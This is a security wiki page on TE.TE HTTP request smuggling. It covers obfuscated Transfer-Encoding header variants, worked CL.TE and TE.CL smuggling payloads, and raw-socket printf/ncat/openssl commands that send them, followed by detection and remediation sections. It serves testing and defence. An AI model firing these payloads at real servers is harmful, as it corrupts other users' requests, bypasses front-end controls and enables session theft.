# TE.TE-Request-Smuggling

TE.TE is the HTTP desync variant used when both the front-end and the back-end support `Transfer-Encoding: chunked`, so the attacker obfuscates the header just enough that exactly one of the two hops fails to recognise it and silently falls back to `Content-Length` — manufacturing a CL.TE or TE.CL differential where none existed by default.

> [!warning] Authorized use only
> TE.TE probing means sending deliberately malformed headers through somebody's production edge, and a successful desync corrupts other users' requests. Test only systems you own or have explicit written authorisation to test, with request smuggling named in scope, and coordinate the window with the operator. The obfuscation fuzzing described here is high-volume by nature — throttle it.

---

## Overview

CL.TE and TE.CL both require one hop to be outright wrong about which framing header wins. Many real deployments are not: both the proxy and the application server implement RFC 9112 §6.1 correctly, prefer `Transfer-Encoding`, and agree. TE.TE attacks that agreement at a lower level — not *which header wins*, but *whether the header is there at all*.

HTTP header parsing is far less standardised in practice than the grammar suggests. Different parsers differ on leading whitespace, on whitespace before the colon, on tab characters, on bare `\n` versus `\r\n` line endings, on duplicate header handling, and on how strictly they match the token `chunked`. If a malformed `Transfer-Encoding` header is **recognised by one hop and discarded by the other**, the discarding hop has no choice but to fall back to `Content-Length`, and you are back to a classic desync:

```text
Front-end sees TE, back-end doesn't  ──>  behaves as TE.CL
Front-end doesn't see TE, back-end does ──> behaves as CL.TE
```

So TE.TE is not a third exploitation primitive — it is a *technique for creating* the first two. Once the obfuscation lands, you craft and confirm the payload exactly as described in [[CL.TE-Request-Smuggling]] or [[TE.CL-Request-Smuggling]].

> [!note] Both hops must be complicit
> The obfuscation must be *malformed enough* that one parser rejects the header, but *not so malformed* that the other parser rejects the whole request or normalises the header back into shape. That narrow window is why TE.TE is fuzzed systematically rather than guessed.

---

## The parsing disagreement

| | Front-end | Back-end | Resulting behaviour |
| --- | --- | --- | --- |
| Baseline (no obfuscation) | recognises `Transfer-Encoding` | recognises `Transfer-Encoding` | Agreement — no desync |
| Obfuscation blinds the **back-end** | still recognises TE → chunked framing | header unrecognised → falls back to `Content-Length` | **TE.CL** |
| Obfuscation blinds the **front-end** | header unrecognised → falls back to `Content-Length` | still recognises TE → chunked framing | **CL.TE** |
| Obfuscation blinds **both** | falls back to `Content-Length` | falls back to `Content-Length` | CL.CL — no desync |
| Obfuscation rejected by front-end | `400 Bad Request` | never reached | No desync, and a useful negative result |

Only the middle two rows are exploitable, and you cannot tell which one you have hit without probing both directions — hence the standard workflow of running the CL.TE timing probe and the TE.CL timing probe against *every* obfuscation form.

---

## Obfuscation variants

Each of these is a candidate `Transfer-Encoding` header. Substitute one at a time into an otherwise-normal request that also carries a `Content-Length`, then run both timing probes.

```http
Transfer-Encoding: xchunked
```

A bogus coding token. A lenient parser that substring-matches for `chunked` still fires; a strict token-matching parser sees an unknown transfer coding.

```http
Transfer-Encoding : chunked
```

Whitespace **before** the colon. RFC 9112 §5.1 requires no whitespace between the field name and the colon and mandates rejecting the message; parsers that instead trim the name accept it, and parsers that treat the whole line as unparseable drop it.

```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```

Duplicate headers with conflicting values. Some parsers take the first occurrence (chunked wins), some take the last (unknown coding, fall back to `Content-Length`), some join them with a comma and then fail to match. Reversing the order is a separate test case.

```http
Transfer-Encoding
: chunked
```

A bare line fold placing the colon at the start of the continuation line. Obsolete line folding was removed in RFC 9112 §5.2, but tolerant parsers still stitch it together.

```http
X: X[\n]Transfer-Encoding: chunked
```

A bare `\n` (LF without CR) embedded in an unrelated header's value. A parser that splits header lines on `\n` alone sees two headers; a parser that requires `\r\n` sees a single header `X` whose value happens to contain a newline. This is the highest-yield variant in practice because the CR/LF strictness split between proxies and application servers is very wide.

```http
Transfer-Encoding:[\t]chunked
```

A horizontal tab instead of a space after the colon. RFC 9110 whitespace rules allow SP and HTAB as optional whitespace, but not every parser implements HTAB.

```http
[space]Transfer-Encoding: chunked
```

A leading space before the field name — the classic obsolete-line-fold shape. Some parsers treat the line as a continuation of the previous header and therefore never see a `Transfer-Encoding` header at all; others trim and accept it.

```http
Transfer-Encoding: chunked, identity
```

A transfer-coding list where `chunked` is not final. RFC 9112 §6.1 requires `chunked` to be the last coding applied; parsers differ on whether a non-final `chunked` is honoured or rejected.

```http
Transfer-Encoding: CHUNKED
```

Case variation. Transfer codings are case-insensitive per the grammar, but hand-rolled comparisons frequently are not.

```http
Transfer-Encoding: chunked[\r]
```

A stray CR inside the value, so the parsed token becomes `chunked\r` rather than `chunked` for any parser that does not strip it.

Combine, do not just enumerate: leading-space plus tab, duplicate headers where the *second* is obfuscated, and the bare-`\n` trick wrapping any of the others are all distinct test cases.

---

## Worked example

Suppose the target's back-end can be blinded by the `Transfer-Encoding: xchunked` form while the front-end still parses it as chunked. That is the **TE.CL** shape: front-end chunked, back-end `Content-Length`.

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: xchunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

Confirm the two numbers exactly as in the plain TE.CL case:

```bash
python3 - <<'EOF'
chunk = (b"GPOST / HTTP/1.1\r\n"
         b"Content-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: 15\r\n"
         b"\r\n"
         b"x=1")
print("chunk size hex:", format(len(chunk), 'x'))   # 5c  (92 bytes)
print("outer Content-Length:", len(b"5c\r\n"))      # 4
EOF
```

- **Front-end**: substring-matches `chunked` inside `xchunked`, frames the body as chunked, reads the 92-byte chunk and the `0` terminator, forwards everything.
- **Back-end**: `xchunked` is not a transfer coding it knows, so the header is discarded and `Content-Length: 4` governs. It consumes `5c\r\n` and stops.
- **Leftover**: the entire chunk body — a complete `GPOST` request — is read as the next request on that connection.

The mirror case, where the *front-end* is blinded, produces the CL.TE shape instead:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: xchunked

0

SMUGGLED
```

```bash
python3 -c 'print(len(b"0\r\n\r\nSMUGGLED"))'
# 13
```

Here the front-end sees no usable `Transfer-Encoding`, counts 13 body bytes and forwards them; the back-end honours the obfuscated header as chunked, stops at the `0` terminator, and leaves `SMUGGLED` behind.

### Sending bytes your client refuses to send

The tab, bare-`\n`, leading-space and pre-colon-whitespace forms cannot be expressed through most HTTP libraries — they validate header names and values. Emit them over a raw socket:

```bash
# Bare-LF obfuscation: the "X: X\nTransfer-Encoding: chunked" form.
# Note the single \n inside the X header value, and \r\n everywhere else.
printf 'POST / HTTP/1.1\r\nHost: target.tld\r\nContent-Length: 13\r\nX: X\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED' \
  | openssl s_client -quiet -connect target.tld:443

# Tab-after-colon obfuscation over cleartext, with ncat.
printf 'POST / HTTP/1.1\r\nHost: target.tld\r\nContent-Length: 13\r\nTransfer-Encoding:\tchunked\r\n\r\n0\r\n\r\nSMUGGLED' \
  | ncat target.tld 80
```

> [!tip] Verify your bytes before you blame the target
> Point the same `printf` at a local listener and read what actually left your machine — shells and terminals mangle `\t` and `\r` in surprising ways. `printf ... | xxd | head` or `ncat -lvkp 8080` on localhost costs ten seconds and saves an hour of chasing a payload that was never sent correctly.

---

## Methodology

1. **Baseline.** One clean request; record status, `Content-Length` of the response, and latency. Without this you cannot recognise an anomaly.
2. **Confirm both hops speak chunked.** Send a well-formed chunked request with no `Content-Length`. If it succeeds, TE is honoured somewhere; if it fails, TE.TE is not the right avenue.
3. **Rule out plain CL.TE and TE.CL first.** Run both unobfuscated timing probes. If either fires, stop — you do not need obfuscation.
4. **Iterate obfuscations, one at a time.** For each variant run the CL.TE probe, then the TE.CL probe. Two probes per variant, both directions, every time.
5. **Record negatives.** A variant that produces `400 Bad Request` at the edge tells you the front-end *rejects* that malformation — useful fingerprinting, and it narrows which parser you are facing.
6. **Confirm with differential response, not timing.** Once a timing hit appears, reproduce it with a two-request, single-connection differential test before claiming a finding.
7. **Fingerprint the pair.** Which obfuscation worked identifies the parsers involved far more precisely than banner grabbing, and the vendor pairing is what belongs in the report.

Automation for step 4 is what `smuggler.py`'s obfuscation mode and Burp's HTTP Request Smuggler extension exist for; see [[Request-Smuggling-Tooling]] and [[Detecting-Request-Smuggling]] for the full decision tree.

---

## Impact

| Outcome | Mechanism | Severity driver |
| --- | --- | --- |
| Desync on an otherwise-compliant stack | Obfuscation manufactures a CL.TE or TE.CL differential where both hops agreed | Targets believed "not vulnerable" after basic testing are exploitable |
| Front-end control bypass | The proxy authorises one request while the back-end executes a different, uninspected one | WAF rules, path allowlists and edge authorisation become advisory |
| Victim request capture | Standard CL.TE/TE.CL capture once the differential exists | Cookies, `Authorization` headers, CSRF tokens |
| Response-queue poisoning | One extra queued response shifts every subsequent pairing on the connection | Sustained cross-user disclosure |
| Web cache poisoning | Smuggled response stored under another URL's cache key | Persistent XSS or redirect to all visitors — see [[Web-Cache-Poisoning]] |
| Availability damage | Malformed-header fuzzing plus corrupted victim requests | Real users receive `400`/`405`; pools wedge during testing |

---

## Detection

### Front-end (proxy / CDN / LB) logs

- **Any malformed `Transfer-Encoding` header at all.** Legitimate clients send exactly `Transfer-Encoding: chunked`. Whitespace before the colon, a tab separator, a leading space on the field name, a value other than `chunked`/`gzip`/`deflate`/`compress`, or duplicate `Transfer-Encoding` headers are all anomalous by definition — log and alert on every one.
- Requests carrying both `Content-Length` and any form of `Transfer-Encoding` — the precondition for all of these attacks.
- Bare `\n` inside header values, and any CR or LF surviving inside a parsed header value.
- **Fuzzing signature**: a single source cycling through many near-identical requests to one endpoint that differ only in the framing header's spelling and whitespace, at a rate no browser produces. This is the loudest and most reliable TE.TE indicator.
- Latency outliers at 5–10 s on endpoints with a fast median, matching a back-end read timeout.

### Back-end (application server) logs

- **A request with no matching client.** The smuggled request is not present in any front-end log line at the correlating timestamp, and — if your front-end stamps a request-ID header — carries no request ID at all. A request-ID gap is conclusive.
- Per-connection request counters that disagree between hops: the back-end handled more logical requests on a connection than the front-end forwarded onto it. Instrument both and reconcile; this is the highest-fidelity detection available.
- **Desynchronised response pairing**: authenticated users receiving responses for paths they never requested, or `400`/`405` errors attributed to sessions doing nothing unusual, clustered in time and all arriving from the front-end's IP.
- Nonsense method tokens in the access log — `GPOST`, `SMUGGLED`, or a token that is clearly the tail of a previous body.
- Requests whose declared `Content-Length` is never satisfied, showing as timed-out request slots and rising pool occupancy.
- A logged request that pairs a victim's `Cookie` with an attacker-shaped path — an implausible identity pairing.

### Network / WAF signatures

- Strict grammar validation on `Transfer-Encoding`: reject anything that is not an exact match for a known coding token list, rather than substring-matching for `chunked`.
- Alert on bytes remaining on the wire after a chunked stream's `0\r\n\r\n` terminator.
- Alert on chunk bodies whose first token is an HTTP method.

---

## Remediation

1. **Reject rather than normalise.** Any request with both `Content-Length` and `Transfer-Encoding`, with duplicate instances of either, or with a malformed framing header must receive `400 Bad Request` and have its connection closed. Guessing intent is what creates the differential; refusing to guess is the fix.
2. **Parse `Transfer-Encoding` strictly at the first hop.** Exact, case-insensitive token matching against a known coding list — never a substring search for `chunked`. Reject unknown codings, non-final `chunked`, and any value containing stray CR, LF or non-token characters.
3. **Enforce RFC 9112 §5.1 message-syntax rules at the edge.** No whitespace between field name and colon; no obsolete line folding; `\r\n` only as the line terminator, with a bare `\n` treated as a fatal error rather than silently accepted or silently ignored. Every TE.TE obfuscation is a message-syntax violation before it is a framing bug.
4. **Normalise before forwarding.** Have the front-end fully de-chunk the body and emit a single accurate `Content-Length` downstream, with `Transfer-Encoding` stripped. A back-end that never sees the header cannot be blinded to it.
5. **Use HTTP/2 end to end.** HTTP/2's length-prefixed binary framing has no `Transfer-Encoding` to obfuscate — RFC 9113 §8.2.2 forbids it outright. Where an h2-to-h1 downgrade is unavoidable, treat the downgrade layer as a hostile trust boundary; see [[HTTP-2-Desync-Attacks]].
6. **Disable back-end connection reuse**, or scope each pooled connection to a single downstream request, so a leftover prefix can only contaminate the attacker's own next request.
7. **Close the connection on any framing anomaly** rather than resetting the parser — a reset parser is precisely what leaves the leftover addressable.
8. **Regression-test the specific parser pair.** The vulnerability is a property of the front-end/back-end *pairing*, not of either product alone, so re-run the obfuscation corpus after every upgrade on either side and record the pairing in the finding.

---

## References

- [PortSwigger Web Security Academy — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger Web Security Academy — Finding HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/finding)
- [PortSwigger Research — James Kettle, "HTTP Desync Attacks: Request Smuggling Reborn" (2019)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- [RFC 9112 §5.1 — Field Line Parsing and whitespace rules](https://www.rfc-editor.org/rfc/rfc9112#section-5.1)
- [RFC 9112 §5.2 — Obsolete Line Folding](https://www.rfc-editor.org/rfc/rfc9112#section-5.2)
- [RFC 9112 §6.1 — Transfer-Encoding](https://www.rfc-editor.org/rfc/rfc9112#section-6.1)
- [RFC 9113 §8.2.2 — Connection-Specific Header Fields in HTTP/2](https://www.rfc-editor.org/rfc/rfc9113#section-8.2.2)
- [CWE-444 — Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html)
- [OWASP WSTG — Testing for HTTP Splitting/Smuggling (WSTG-INPV-15)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling)

---

## Related

- [[HTTP-Request-Smuggling]] — the module hub covering the framing root cause and every variant.
- [[CL.TE-Request-Smuggling]] — the shape TE.TE collapses into when the front-end is the blinded hop.
- [[TE.CL-Request-Smuggling]] — the shape TE.TE collapses into when the back-end is the blinded hop.
- [[Detecting-Request-Smuggling]] — probe ordering and the variant decision tree that drives obfuscation fuzzing.
- [[Exploiting-Request-Smuggling]] — turning the resulting desync into control bypass and request capture.
- [[Request-Smuggling-Tooling]] — automated obfuscation fuzzing with `smuggler.py` and Burp's smuggler extension.
- [[HTTP-2-Desync-Attacks]] — the downgrade-driven successor to header-obfuscation desync.
- [[CRLF-injection]] — the response-side counterpart of "an injected line break splits the message".
- [[HTTP-Host-Header-Attacks]] — sibling parser-differential family with the same ambiguity root cause.
- [[Burp-Suite]] — sending malformed headers Repeater would otherwise repair.
